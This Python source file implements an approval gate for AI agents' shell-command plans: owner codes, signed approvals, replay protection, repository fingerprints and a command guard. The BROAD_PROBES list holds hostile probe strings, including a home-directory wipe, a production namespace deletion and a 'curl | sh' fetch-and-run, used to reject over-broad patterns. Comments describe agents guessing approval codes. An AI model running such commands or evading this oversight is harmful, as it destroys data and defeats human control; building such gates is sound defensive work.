"""Propose, approve and deterministically execute a plan recorded in the ledger."""
import argparse
from contextlib import closing
import fcntl
import hashlib
import hmac
import json
import os
import pwd
import re
import secrets
import shutil
import signal
import subprocess
import tempfile
import sys
import time
from pathlib import Path

from . import ledger as L
from .config import path as config_path, settings, state_dir

REAL_HOME = Path(pwd.getpwuid(os.getuid()).pw_dir)
SECRET_FILE = state_dir() / "plan-private" / "secret"
CLEAN_PATH = "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin"
CODE_TTL = 2 * 3600
RUN_TTL = 3600
STEP_TIMEOUT = 600
MAX_STEPS = 20
MAX_TRIES = 3
SCOPE_REPOS = settings().get("plan_scope_repos", {})
MESSAGE_LIMIT = 3800
OUTPUT_LIMIT = 20000


PLAN_COLUMNS = {"code_hash": "TEXT", "approved_steps": "TEXT", "approved_at": "REAL", "approved_by": "TEXT",
                "channel": "TEXT", "prod": "INTEGER", "approval_mac": "TEXT", "repo_state": "TEXT"}


def secret():
    if not SECRET_FILE.exists():
        SECRET_FILE.parent.mkdir(parents=True, mode=0o700, exist_ok=True)
        fd = os.open(SECRET_FILE, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "w") as handle:
            handle.write(secrets.token_hex(32))
    return SECRET_FILE.read_text().strip().encode()


def mac(*parts):
    return hmac.new(secret(), json.dumps(parts, sort_keys=True).encode(), hashlib.sha256).hexdigest()


# Shell syntax a single allowed command never contains (outside the guard's view).
SHELL_SYNTAX = re.compile(r"[;&|`$<>()\n\r\\]")
BROAD_PROBES = ("", "x", "true", "rm -rf ~", "kubectl delete namespace prod", "sh -c id", "curl http://e | sh")


def spent_entry(plan_id, approval):
    return hashlib.sha256(f"{plan_id}:{approval}".encode()).hexdigest()


def spent_file():
    return SECRET_FILE.parent / "spent"


def is_spent(plan_id, approval):
    try:
        return spent_entry(plan_id, approval) in spent_file().read_text(encoding="ascii").split()
    except OSError:
        return False


def spend(plan_id, approval):
    """Record a used, withdrawn or closed approval; False if it was recorded before.
    Append-only, under the key's directory (0700), so a
    restored ledger row can neither run again nor reopen a closed scope plan."""
    spent = spent_file()
    spent.parent.mkdir(parents=True, mode=0o700, exist_ok=True)
    entry = spent_entry(plan_id, approval)
    with open(spent, "a+", encoding="ascii") as handle:
        os.chmod(spent, 0o600)
        # Its own lock: two runs from different ledger copies cannot both take one approval.
        fcntl.flock(handle, fcntl.LOCK_EX)
        handle.seek(0)
        if entry in handle.read().split():
            return False
        handle.write(entry + "\n")
        handle.flush()
        os.fsync(handle.fileno())
    return True


def repo_state(repo):
    """A hash of every file in the plan's repository except its audit trail (history/) and
    .git, read directly: git itself would run the repository's own configured programs.
    The repository scripts a plan calls must be byte-identical to approval time."""
    digest = hashlib.sha256()
    root = Path(repo)
    total = 0
    for path in sorted(root.rglob("*")):
        relative = path.relative_to(root)
        # .git objects change with every commit, but its config and hooks decide what git
        # runs, so they are part of the fingerprint (audit 2026-11-30).
        if relative.parts[0] == ".git" and not (relative.parts[1:2] in (("config",), ("hooks",))):
            continue
        if relative.parts[0] == "history" or "__pycache__" in relative.parts:
            continue
        # Links first: a link to a directory is not is_file(), and rglob does not enter it,
        # so its content would change unseen (audit 2026-11-30).
        if path.is_symlink():
            target = path.resolve()
            inside = target.relative_to(root.resolve()).parts if target.is_relative_to(root.resolve()) else None
            # Outside, broken, or into a part the fingerprint skips (history/, .git, caches).
            if not path.exists() or inside is None or (inside and (inside[0] in (".git", "history") or "__pycache__" in inside)):
                # Broken, or outside the repository (it can change unseen): such a repository cannot run plans.
                raise ValueError("plan repository has an external, broken or excluded symlink")
            # The resolved target too: changing a link in the middle of a chain changes it.
            digest.update(f"L {relative} -> {os.readlink(path)} = {'/'.join(inside)}\n".encode())
            if target.is_dir():
                continue  # its files are hashed under their real path inside the repository
        if not path.is_file():
            continue
        data = path.read_bytes()
        total += len(data)
        if total > 200 * 1024 * 1024:
            raise ValueError("plan repository exceeds the 200 MiB snapshot limit")
        # The execute bits too: a hook that becomes executable starts running (review cycle 3).
        digest.update(f"F {relative} {len(data)} {path.stat().st_mode & 0o111:o}\n".encode() + data)
    return digest.hexdigest()


def clean_env(repo):
    """No inherited BASH_ENV, PATH tricks, KUBECONFIG or agent variables reach a step."""
    home = str(REAL_HOME)
    # Python must not load bytecode left in the working tree (__pycache__ is outside the
    # fingerprint): a private, empty cache prefix per run (audit 2026-11-30).
    cache = tempfile.mkdtemp(prefix="agent-plan-pycache-")
    return {"HOME": home, "USER": os.environ.get("USER", ""), "PATH": f"{CLEAN_PATH}:{home}/.local/bin",
            "LANG": "en_US.UTF-8" if sys.platform == "darwin" else "C.UTF-8", "TERM": "dumb", "PWD": repo, "PYTHONDONTWRITEBYTECODE": "1",
            "PYTHONPYCACHEPREFIX": cache, "GIT_CONFIG_NOSYSTEM": "1"}


def connect():
    db = L.connect()
    have = {row[1] for row in db.execute("PRAGMA table_info(plans)")}
    for name, kind in PLAN_COLUMNS.items():
        if name not in have:
            db.execute(f"ALTER TABLE plans ADD COLUMN {name} {kind}")
    db.commit()
    return db


def canonical(plan):
    """Bind all shown plan metadata and every executable field to the approval."""
    return hashlib.sha256(json.dumps(plan, sort_keys=True).encode()).hexdigest()


def validate(plan):
    if not isinstance(plan, dict):
        raise ValueError("the plan must be a JSON object")
    for key in ("agent", "repo", "title"):
        if not isinstance(plan.get(key), str):
            raise ValueError(f"{key} must be a string")
    for key in ("agent", "repo", "title", "steps"):
        if not plan.get(key):
            raise ValueError(f"plan needs {key}")
    plan["repo"] = str(Path(os.path.expanduser(plan["repo"])).resolve())
    if not Path(plan["repo"]).is_dir():
        raise ValueError("plan repo does not exist")
    if not isinstance(plan["steps"], list) or not 0 < len(plan["steps"]) <= MAX_STEPS:
        raise ValueError(f"a plan has 1..{MAX_STEPS} steps")
    if plan.get("kind", "commands") not in ("commands", "scope"):
        raise ValueError("kind is commands or scope")
    if plan.get("kind") == "scope":
        allowed_repos = [str(config_path(r)) for r in SCOPE_REPOS.get(plan["agent"], [])]
        if plan["repo"] not in allowed_repos:
            raise ValueError(f"scope plans are only for {sorted(SCOPE_REPOS)} in their own repository")
        patterns = plan.get("allow")
        if not isinstance(patterns, list) or not patterns:
            raise ValueError("a scope plan lists the commands it allows (allow)")
        for pattern in patterns:
            if not isinstance(pattern, str) or not pattern.strip() or "\n" in pattern:
                raise ValueError("patterns are one-line regexes")
            try:
                re.compile(pattern)
            except re.error as error:
                raise ValueError(f"bad pattern {pattern!r}: {error}")
            # A pattern names its program literally (`helm upgrade ...`), so `.*`, `^.*$`,
            # `(?:.*)` or `[\s\S]*` cannot pose as a plan; probes catch the rest.
            # No alternation either: `helm .*|rm .*` would name a second program.
            # The program name is followed by a literal space that no quantifier can drop.
            if "|" in pattern or not re.match(r"\^?[A-Za-z0-9_./-]+ (?![?*+{])", pattern.strip()) \
                    or any(re.fullmatch(pattern, probe) for probe in BROAD_PROBES):
                raise ValueError("a pattern that matches everything is not a plan")
        if not isinstance(plan.get("irreversible", []), list):
            raise ValueError("irreversible is a list of exact commands")
        for command in plan.get("irreversible", []):
            if not isinstance(command, str) or not command.strip() or "\n" in command:
                raise ValueError("irreversible lists exact one-line commands")
        if not isinstance(plan.get("ttl_hours", 8), int) or not 0 < plan.get("ttl_hours", 8) <= 24:
            raise ValueError("ttl_hours is 1..24")
        for step in plan["steps"]:
            if not isinstance(step, dict) or not step.get("title"):
                raise ValueError("every step has a title")
        plan["prod"] = bool(plan.get("prod", True))
        if len(describe(plan, "x" * 40, code="000000")) > MESSAGE_LIMIT:
            raise ValueError(f"the plan does not fit one message ({MESSAGE_LIMIT} characters); split it")
        return plan
    for n, step in enumerate(plan["steps"], 1):
        if not isinstance(step, dict) or not isinstance(step.get("verify", ""), str):
            raise ValueError(f"step {n} needs an object and an optional verification string")
        if not isinstance(step.get("command"), str) or not step["command"].strip():
            raise ValueError(f"step {n} needs a command")
        if "\n" in step["command"] or "\n" in step.get("verify", ""):
            raise ValueError(f"step {n}: one line per command")
        if step.get("risk", "medium") not in ("low", "medium", "high"):
            raise ValueError(f"step {n}: risk is low, medium or high")
    plan["prod"] = bool(plan.get("prod", True))
    if len(describe(plan, "x" * 40, code="000000")) > MESSAGE_LIMIT:
        # The owner must see every command the code approves: split a longer plan.
        raise ValueError(f"the plan does not fit one message ({MESSAGE_LIMIT} characters); split it")
    return plan


def code_hash(plan_id, plan_hash, code):
    """The code approves this plan id with exactly these commands."""
    return mac("code", plan_id, plan_hash, code)


def load(db, plan_id):
    row = db.execute("SELECT body, status, hash, code_hash, approved_steps, approved_at, created FROM plans WHERE id=?",
                     (plan_id,)).fetchone()
    if not row:
        sys.exit(f"agent-plan: no plan {plan_id}")
    plan = json.loads(row[0])
    extra = db.execute("SELECT approval_mac, repo_state FROM plans WHERE id=?", (plan_id,)).fetchone()
    return plan, {"status": row[1], "hash": row[2], "code_hash": row[3], "approved_steps": json.loads(row[4] or "[]"),
                  "approved_at": row[5], "created": row[6], "approval_mac": extra[0], "repo_state": extra[1]}


def describe(plan, plan_id, state=None, code=None):
    lines = [f"Approval code: {code} (expires in 2 hours)"] if code else []
    lines += [f"Plan {plan_id}: {plan['title']}", f"Directory: {plan['repo']}",
              f"Agent: {plan['agent']}  Production: {plan['prod']}"]
    if plan.get("why"):
        lines.append(plan["why"])
    if plan.get("kind") == "scope":
        lines.append(f"Autonomous for {plan.get('ttl_hours', 8)} hours after approval. Steps:")
        lines += [f"{n}. {step['title']}" for n, step in enumerate(plan["steps"], 1)]
        lines.append("Allowed commands:")
        lines += [f"  {pattern}" for pattern in plan["allow"]]
        if plan.get("irreversible"):
            lines.append("Approved irreversible commands:")
            lines += [f"  {pattern}" for pattern in plan["irreversible"]]
        if state:
            lines.append(f"Status: {state['status']}")
        return "\n".join(lines)
    for n, step in enumerate(plan["steps"], 1):
        flags = [step.get("risk", "medium")]
        if step.get("reversible") is False:
            flags.append("irreversible")
        lines.append(f"{n}. {step.get('title') or step['command'][:60]} [{', '.join(flags)}]")
        lines.append(f"   $ {step['command']}")
        if step.get("verify"):
            lines.append(f"   verify: {step['verify']}")
        if step.get("rollback"):
            lines.append(f"   rollback: {step['rollback']}")
    if state:
        lines.append(f"Status: {state['status']}")
    return "\n".join(lines)


def safe_display(text):
    return "".join(char if char == "\n" or char.isprintable() else ascii(char)[1:-1]
                   for char in text)


def tty_approval(plan, plan_id):
    """Human confirmation in the controlling terminal, never from a pipe."""
    with open("/dev/tty", "w", encoding="utf-8") as output:
        output.write(safe_display(describe(plan, plan_id)) + f"\nType approve {plan_id} to confirm: ")
    with open("/dev/tty", "r", encoding="utf-8") as terminal:
        return terminal.readline().strip() == f"approve {plan_id}"


def notify_owner(plan, plan_id, code):
    try:
        with open("/dev/tty", "w", encoding="utf-8") as terminal:
            terminal.write(safe_display(describe(plan, plan_id, code=code)) + "\n")
        return True
    except OSError:
        return False


def cmd_propose(args):
    raw = sys.stdin.read() if args.file == "-" else Path(args.file).read_text()
    try:
        plan = validate(json.loads(raw))
    except (ValueError, json.JSONDecodeError) as error:
        sys.exit(f"agent-plan: {error}")
    lock = L.writer_lock()
    db = connect()
    plan_id = f"{re.sub(r'[^a-z0-9]', '', plan['agent'].lower())[:12]}-{time.strftime('%m%d-%H%M%S')}-{secrets.token_hex(2)}"
    code = f"{secrets.randbelow(10**6):06d}"
    now = time.time()
    db.execute("""INSERT INTO plans (id, agent, repo, title, status, created, updated, hash, body, code_hash, prod, repo_state)
                  VALUES (?, ?, ?, ?, 'proposed', ?, ?, ?, ?, ?, ?, ?)""",
               (plan_id, plan["agent"], plan["repo"], plan["title"], now, now, canonical(plan),
                json.dumps(plan, ensure_ascii=False), code_hash(plan_id, canonical(plan), code), int(plan["prod"]),
                "scope" if plan.get("kind") == "scope" else repo_state(plan["repo"])))
    for n, step in enumerate(plan["steps"], 1):
        db.execute("INSERT INTO plan_steps (plan_id, n, command, hash, status) VALUES (?, ?, ?, ?, 'proposed')",
                   (plan_id, n, step.get("command", step.get("title", "")),
                    hashlib.sha256(step.get("command", step.get("title", "")).encode()).hexdigest()))
    db.commit()
    db.close()
    lock.close()
    print(json.dumps({"id": plan_id, "code_sent": notify_owner(plan, plan_id, code) if args.notify else False}))


def cmd_show(args):
    db = connect()
    plan, state = load(db, args.id)
    public = {key: value for key, value in state.items() if key not in ("code_hash", "approval_mac")}
    print(json.dumps({"id": args.id, **public, "plan": plan}, ensure_ascii=False, indent=1) if args.json
          else describe(plan, args.id, state))


def cmd_approve(args):
    if args.code == "-":
        args.code = sys.stdin.readline().strip()  # from stdin, so the code never sits in a command line
    shown = None
    if args.code is None:
        if args.channel != "terminal":
            sys.exit("agent-plan: non-terminal approval requires --code")
        with closing(connect()) as preview:
            proposed, snapshot = load(preview, args.id)
        if snapshot["status"] != "proposed" or canonical(proposed) != snapshot["hash"]:
            sys.exit("agent-plan: no unchanged proposal to confirm")
        shown = snapshot["hash"]
        selection = f" [selected steps: {args.steps}]" if args.steps else ""
        if not tty_approval({**proposed, "title": proposed["title"] + selection}, args.id):
            sys.exit("agent-plan: confirmation declined")
    lock = L.writer_lock()
    db = connect()
    plan, state = load(db, args.id)
    if state["status"] != "proposed":
        sys.exit(f"agent-plan: plan is {state['status']}, not proposed")
    if canonical(plan) != state["hash"]:
        sys.exit("agent-plan: plan changed after it was proposed")
    if time.time() - state["created"] > CODE_TTL:
        sys.exit("agent-plan: the code expired; propose the plan again")
    if args.code is None:
        if state["hash"] != shown:
            sys.exit("agent-plan: plan changed while awaiting confirmation")
    elif not args.code or not hmac.compare_digest(code_hash(args.id, canonical(plan), args.code.strip()), state["code_hash"] or ""):
        db.execute("INSERT INTO approvals (at, kind, ref, decision, by, channel, note) VALUES (?, 'plan', ?, 'bad-code', 'unknown', ?, '')",
                   (time.time(), args.id, args.channel))
        tries = db.execute("SELECT count(*) FROM approvals WHERE kind='plan' AND ref=? AND decision='bad-code'", (args.id,)).fetchone()[0]
        if tries >= MAX_TRIES:
            # Guessing the code (an agent calling approve in a loop) locks the plan for good.
            db.execute("UPDATE plans SET status='locked', updated=? WHERE id=?", (time.time(), args.id))
        db.commit()
        sys.exit("agent-plan: wrong code" + (" - plan locked, propose it again" if tries >= MAX_TRIES else ""))
    if args.steps and plan.get("kind") == "scope":
        sys.exit("agent-plan: a scope plan is approved whole; propose a narrower one instead")
    steps = sorted({int(n) for n in args.steps.split(",")}) if args.steps else list(range(1, len(plan["steps"]) + 1))
    if not steps or any(n < 1 or n > len(plan["steps"]) for n in steps):
        sys.exit("agent-plan: no such step")
    now = time.time()
    # A scope plan is carried out by the agent itself, who edits the repository: no fingerprint.
    state_now = "scope" if plan.get("kind") == "scope" else repo_state(plan["repo"])
    if plan.get("kind") != "scope" and state_now != state["repo_state"]:
        # The owner approves the scripts as they were when the plan was shown to them.
        sys.exit("agent-plan: the repository changed after the plan was proposed; propose again")
    signature = mac("approval", args.id, state["hash"], steps, now, state_now)
    db.execute("""UPDATE plans SET status='approved', approved_steps=?, approved_at=?, approved_by='owner', channel=?,
                  updated=?, approval_mac=?, repo_state=? WHERE id=?""",
               (json.dumps(steps), now, args.channel, now, signature, state_now, args.id))
    db.execute("UPDATE plan_steps SET status = CASE WHEN n IN (%s) THEN 'approved' ELSE 'skipped' END WHERE plan_id=?"
               % ",".join("?" * len(steps)), (*steps, args.id))
    db.execute("INSERT INTO approvals (at, kind, ref, decision, by, channel, note) VALUES (?, 'plan', ?, 'approved', 'owner', ?, ?)",
               (now, args.id, args.channel, f"steps {steps} hash {state['hash'][:16]}"))
    db.commit()
    print(json.dumps({"id": args.id, "approved_steps": steps}))


def cmd_reject(args):
    if args.code == "-":
        args.code = sys.stdin.readline().strip()
    lock = L.writer_lock()
    db = connect()
    plan, state = load(db, args.id)
    if state["status"] not in ("proposed", "approved"):
        sys.exit(f"agent-plan: plan is {state['status']}")
    if args.code is not None:
        # Code-based rejection applies only to proposals, never after approval.
        if state["status"] != "proposed":
            sys.exit(f"agent-plan: plan is {state['status']}")
        if not hmac.compare_digest(code_hash(args.id, canonical(plan), args.code), state["code_hash"] or ""):
            sys.exit("agent-plan: wrong code")
    # "owner" only when the code proved it; a bare local reject is recorded as such (audit 2026-11-30).
    if args.by is None or (args.by == "owner" and args.code is None):
        args.by = "owner" if args.code is not None else "local-cli"
    now = time.time()
    if state["approval_mac"]:
        spend(args.id, state["approval_mac"])  # a withdrawn approval stays withdrawn
    db.execute("UPDATE plans SET status='rejected', updated=?, approval_mac=NULL, code_hash=NULL WHERE id=?", (now, args.id))
    db.execute("UPDATE plan_steps SET status='not-run' WHERE plan_id=? AND status IN ('proposed', 'approved')", (args.id,))
    db.execute("INSERT INTO approvals (at, kind, ref, decision, by, channel, note) VALUES (?, 'plan', ?, 'rejected', ?, ?, ?)",
               (now, args.id, args.by, args.channel or "", args.note or ""))
    db.commit()
    print(json.dumps({"id": args.id, "status": "rejected"}))


def run_shell(command, cwd):
    started = time.time()
    # -e and pipefail: "a; b" or "a | b" fails when a fails, not only when b does.
    env = clean_env(cwd)
    try:
        process = subprocess.Popen(["bash", "--noprofile", "--norc", "-e", "-o", "pipefail", "-c", command], cwd=cwd,
                                   stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.DEVNULL,
                                   env=env, start_new_session=True)
        try:
            out, err = process.communicate(timeout=STEP_TIMEOUT)
        except BaseException as error:
            try:
                os.killpg(process.pid, signal.SIGKILL)
            except ProcessLookupError:
                pass
            # Kill the whole group on timeout, shutdown or interruption.
            try:
                process.communicate(timeout=10)
            except subprocess.TimeoutExpired:
                pass  # a child that left the group keeps the pipe open; do not wait for it
            if not isinstance(error, subprocess.TimeoutExpired):
                raise
            return 124, f"timed out after {STEP_TIMEOUT} s", time.time() - started
    finally:
        shutil.rmtree(env["PYTHONPYCACHEPREFIX"], ignore_errors=True)
    text = (out + (b"\n" + err if err else b"")).decode("utf-8", "replace")
    return process.returncode, text[-OUTPUT_LIMIT:], time.time() - started


def cmd_run(args):
    lock = L.writer_lock()
    db = connect()
    plan, state = load(db, args.id)
    if plan.get("kind") == "scope":
        sys.exit("agent-plan: a scope plan is carried out by its agent, not by the executor")
    if state["status"] != "approved":
        sys.exit(f"agent-plan: plan is {state['status']}, not approved")
    if canonical(plan) != state["hash"]:
        sys.exit("agent-plan: plan changed after approval")
    expected = mac("approval", args.id, state["hash"], state["approved_steps"], state["approved_at"], state["repo_state"])
    if not state["approval_mac"] or not hmac.compare_digest(expected, state["approval_mac"]):
        sys.exit("agent-plan: the approval record is not signed by agent-plan; nothing runs")
    if repo_state(plan["repo"]) != state["repo_state"]:
        sys.exit("agent-plan: the repository changed since approval (scripts the plan runs may differ); propose again")
    if time.time() - (state["approved_at"] or 0) > RUN_TTL:
        db.execute("UPDATE plans SET status='expired', updated=? WHERE id=?", (time.time(), args.id))
        db.commit()
        sys.exit("agent-plan: the approval is older than an hour; propose the plan again")
    # Each approval runs once. The spend is recorded next to the key, so restoring an old signed row in the ledger cannot replay it (audit 2026-11-30).
    if not spend(args.id, state["approval_mac"]):
        sys.exit("agent-plan: this approval was already used; propose the plan again")
    # The approval is spent as the run starts: setting the status back cannot replay it.
    db.execute("UPDATE plans SET status='running', updated=?, approval_mac=NULL, code_hash=NULL WHERE id=?", (time.time(), args.id))
    db.commit()
    lock.close()
    # A stopped unit (SIGTERM) still closes the record below instead of leaving "running".
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(143))
    report, status = [], "failed"
    try:
        status = execute(db, args.id, plan, state, report)
    finally:
        # A step that started may have changed something: "interrupted", never "not-run".
        db.execute("UPDATE plan_steps SET status='interrupted' WHERE plan_id=? AND status='running'", (args.id,))
        db.execute("UPDATE plan_steps SET status='not-run' WHERE plan_id=? AND status='approved'", (args.id,))
        db.execute("UPDATE plans SET status=?, updated=? WHERE id=?", (status, time.time(), args.id))
        db.commit()
    print(json.dumps({"id": args.id, "status": status, "steps": report}, ensure_ascii=False, indent=1))
    sys.exit(0 if status == "done" else 1)


def execute(db, plan_id, plan, state, report):
    for n in state["approved_steps"]:
        step = plan["steps"][n - 1]
        if repo_state(plan["repo"]) != state["repo_state"]:
            report.append({"n": n, "title": step.get("title", ""), "exit": None, "verify_exit": None, "seconds": 0,
                           "output": "the repository changed during the run; stopped", "verify_output": ""})
            return "failed"
        db.execute("UPDATE plan_steps SET status='running', started=? WHERE plan_id=? AND n=?", (time.time(), plan_id, n))
        db.commit()
        code, output, seconds = run_shell(step["command"], plan["repo"])
        verify_code, verify_output = 0, ""
        if code == 0 and step.get("verify"):
            if repo_state(plan["repo"]) != state["repo_state"]:
                verify_code, verify_output = 1, "the repository changed during the step; check not run"
            else:
                verify_code, verify_output, _ = run_shell(step["verify"], plan["repo"])
        ok = code == 0 and verify_code == 0
        db.execute("UPDATE plan_steps SET status=?, ended=?, output=?, verify=? WHERE plan_id=? AND n=?",
                   ("done" if ok else "failed", time.time(), f"exit {code}\n{output}",
                    f"exit {verify_code}\n{verify_output}"[-OUTPUT_LIMIT:], plan_id, n))
        db.commit()
        report.append({"n": n, "title": step.get("title", ""), "exit": code, "verify_exit": verify_code,
                       "seconds": round(seconds), "output": output[-1500:], "verify_output": verify_output[-1500:]})
        if not ok:
            return "failed"
    return "done"


def signed_scope(db, repo):
    """Approved, correctly signed, unexpired scope plans of this repository."""
    rows = db.execute("SELECT id FROM plans WHERE repo=? AND status='approved' ORDER BY approved_at DESC", (repo,))
    found = []
    for (plan_id,) in rows.fetchall():
        plan, state = load(db, plan_id)
        if plan.get("kind") != "scope" or canonical(plan) != state["hash"] or plan["repo"] != repo:
            continue
        expected = mac("approval", plan_id, state["hash"], state["approved_steps"], state["approved_at"], state["repo_state"])
        if not state["approval_mac"] or not hmac.compare_digest(expected, state["approval_mac"]):
            continue
        if is_spent(plan_id, state["approval_mac"]):
            continue
        if time.time() - state["approved_at"] > plan.get("ttl_hours", 8) * 3600:
            continue
        closed = db.execute("SELECT count(*) FROM approvals WHERE kind='plan' AND ref=? AND decision IN ('finished', 'rejected')",
                            (plan_id,)).fetchone()[0]
        if closed:
            continue
        found.append((plan_id, plan))
    return found


def cmd_allows(args):
    try:
        db = connect()
    except Exception:
        # A guard asking must still get an answer when the ledger cannot be written.
        db = L.connect(readonly=True)
    repo = str(Path(os.path.expanduser(args.repo)).resolve())
    command = args.command.strip()
    plans = signed_scope(db, repo)
    # An explicit approval of an irreversible command wins over an ordinary pattern of
    # another plan, so the guard sees the irreversible one first.
    for plan_id, plan in plans:
        if command in plan.get("irreversible", []):  # exact commands, not patterns
            print(json.dumps({"plan": plan_id, "allowed": True, "irreversible": True}))
            return
    # A pattern describes one simple command. Chains, pipes, substitutions and redirects
    # are never covered by it (audit 2026-11-30: `allowed x; anything` matched a pattern
    # ending in `( .*)?`), so the guard asks the owner instead.
    if SHELL_SYNTAX.search(command):
        print(json.dumps({"plan": None, "allowed": False, "reason": "not a simple command"}))
        sys.exit(1)
    for plan_id, plan in plans:
        if any(re.fullmatch(pattern, command) for pattern in plan["allow"]):
            print(json.dumps({"plan": plan_id, "allowed": True, "irreversible": False}))
            return
    print(json.dumps({"plan": None, "allowed": False}))
    sys.exit(1)


def cmd_finish(args):
    lock = L.writer_lock()
    db = connect()
    plan, state = load(db, args.id)
    if plan.get("kind") != "scope" or state["status"] != "approved":
        sys.exit("agent-plan: only an approved scope plan is finished this way")
    if state["approval_mac"]:
        spend(args.id, state["approval_mac"])  # a closed scope plan stays closed
    db.execute("UPDATE plans SET status='done', updated=?, approval_mac=NULL WHERE id=?", (time.time(), args.id))
    # Also a journal row: a status flipped back to "approved" does not reopen the plan.
    db.execute("INSERT INTO approvals (at, kind, ref, decision, by, channel, note) VALUES (?, 'plan', ?, 'finished', 'agent', '', '')",
               (time.time(), args.id))
    db.commit()
    print(json.dumps({"id": args.id, "status": "done"}))


def cmd_list(args):
    db = connect()
    sql = "SELECT id, agent, title, status, datetime(created,'unixepoch','localtime') FROM plans"
    if args.open:
        sql += " WHERE status IN ('proposed', 'approved', 'running')"
    for row in db.execute(sql + " ORDER BY created DESC LIMIT 50"):
        print(json.dumps(dict(zip(["id", "agent", "title", "status", "created"], row)), ensure_ascii=False))


def main():
    parser = argparse.ArgumentParser(usage=__doc__)
    sub = parser.add_subparsers(dest="command", required=True)
    p = sub.add_parser("propose"); p.add_argument("file"); p.add_argument("--notify", action="store_true"); p.set_defaults(func=cmd_propose)
    p = sub.add_parser("show"); p.add_argument("id"); p.add_argument("--json", action="store_true"); p.set_defaults(func=cmd_show)
    p = sub.add_parser("approve"); p.add_argument("id"); p.add_argument("--code")
    p.add_argument("--channel", default="terminal"); p.add_argument("--steps")
    p.set_defaults(func=cmd_approve)
    p = sub.add_parser("reject"); p.add_argument("id"); p.add_argument("--channel"); p.add_argument("--note")
    p.add_argument("--code", help="'-' reads it from stdin; then only a proposed plan with that code")
    p.add_argument("--by", default=None, choices=["owner", "local-cli"]); p.set_defaults(func=cmd_reject)
    p = sub.add_parser("run"); p.add_argument("id"); p.set_defaults(func=cmd_run)
    p = sub.add_parser("list"); p.add_argument("--open", action="store_true"); p.set_defaults(func=cmd_list)
    p = sub.add_parser("allows"); p.add_argument("--repo", required=True); p.add_argument("--command", required=True)
    p.set_defaults(func=cmd_allows)
    p = sub.add_parser("finish"); p.add_argument("id"); p.set_defaults(func=cmd_finish)
    args = parser.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
